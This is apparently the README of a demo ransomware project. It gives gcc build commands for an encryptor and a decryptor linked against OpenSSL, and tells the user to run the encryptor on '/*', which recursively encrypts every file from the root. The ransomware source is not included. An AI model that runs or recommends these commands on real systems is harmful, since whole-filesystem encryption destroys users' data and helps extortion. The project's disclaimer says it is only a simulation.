# Ransomware-demo-kxhaqwsx
This project is for simulating extortion only and should not be used for illegal purposes.

# Make

Make encrypt

```C
gcc -Wall -Wextra -O2 -o encrypt ransomware.c -lssl -lcrypto
```


---


Make decrypt

```C
gcc -Wall -Wextra -O2 -o decrypt decrypt.c -lssl -lcrypto
```

# Use

## Encrypt

```bash
chmod +x encrypt #Add Execute Permissions
./encrypt /* #Encryption All Path(Recursively search all subfolders and files)
```

---

## Decrypt

```bash
chmod +x decrypt #Add Execute Permissions
./decrypt /* #Decryption All Path(Recursively search all subfolders and files)
```